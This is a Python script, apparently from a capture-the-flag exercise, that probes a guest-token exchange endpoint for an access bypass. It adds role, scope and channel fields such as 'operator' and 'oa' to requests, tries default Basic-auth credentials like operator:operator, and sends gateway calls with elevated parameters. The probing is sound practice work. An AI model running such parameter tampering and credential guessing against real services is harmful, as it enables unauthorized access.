#!/usr/bin/env python3
"""Probe4: 'oa'/'ga' channel theme + gw/v2 negotiation on /api/token/exchange."""
import sys, json, time, urllib.request, urllib.error, base64
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

OK400 = b'{"error":"bad request"}'

def req(method, path, obj=None, headers=None):
    h = {"user-agent": gw.UA}
    data = None
    if obj is not None:
        data = json.dumps(obj).encode(); h["content-type"] = "application/json"
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()

def main():
    st, hd, b = req("POST", "/api/session", {})
    tok = json.loads(b)["guest_token"]
    print("tok", tok[:30], flush=True)
    time.sleep(1.0)
    n = 0; diffs = 0

    def trial(tag, body):
        nonlocal n, diffs
        st, hd, b = req("POST", "/api/token/exchange", body)
        n += 1
        if not (st == 400 and b.strip() == OK400):
            print("DIFF", tag, json.dumps(body), "=>", st, b[:400], flush=True); diffs += 1
        time.sleep(1.0)

    # gw/v2 negotiation theme
    for f in ["transport", "version", "protocol", "to", "dst", "target_version", "target", "v",
              "upgrade", "upgrade_to", "next", "new_transport"]:
        for v in ["gw/v2", "v2", 2]:
            trial("v2", {"guest_token": tok, f: v})

    # oa channel theme (trimmed)
    for f in ["channel", "access", "level", "typ", "type", "role", "scope", "mode", "kind",
              "access_level", "op", "operator"]:
        for v in ["oa", "ga"]:
            trial("oa", {"guest_token": tok, f: v})

    # access-code-ish fields
    for f in ["access_code", "code", "operator_code", "passcode", "pin", "operator_key",
              "access_key", "operator_access", "review_code", "incident_code"]:
        trial("code", {"guest_token": tok, f: "oa"})

    # list-valued scope
    for f in ["scope", "scopes", "roles", "channels"]:
        trial("list", {"guest_token": tok, f: ["operator"]})
        trial("list", {"guest_token": tok, f: ["oa"]})

    # token key instead of guest_token
    for f in ["channel", "access", "level"]:
        trial("tokenkey", {"token": tok, f: "oa"})

    print("exchange done n", n, "diffs", diffs, flush=True)

    for cred in ["ops_demo:ops_demo", "operator:operator", "operator:ops_demo"]:
        hdr = {"Authorization": "Basic " + base64.b64encode(cred.encode()).decode()}
        st, hd, b = req("POST", "/api/token/exchange", {}, headers=hdr)
        n += 1
        print("BASIC", cred, "=>", st, b[:120], flush=True)
        time.sleep(1.0)

    g = gw.Gateway(); g.boot()
    for op, args in [("status", {"channel": "oa"}), ("search", {"q": "%", "channel": "oa"}),
                     ("ping", {"channel": "oa"}), ("status", {"access": "oa"}),
                     ("status", {"level": "oa"}), ("status", {"channel": "oa", "role": "operator"}),
                     ("status", {"transport": "gw/v2"}), ("status", {"version": "gw/v2"})]:
        try:
            r = g.call(op, args)
        except Exception as e:
            print("GW EXC", op, e, flush=True); break
        print("GW", op, json.dumps(args), "=>", json.dumps(r)[:200], flush=True)
        time.sleep(1.0)
    print("DONE n", n, flush=True)

if __name__ == '__main__':
    main()
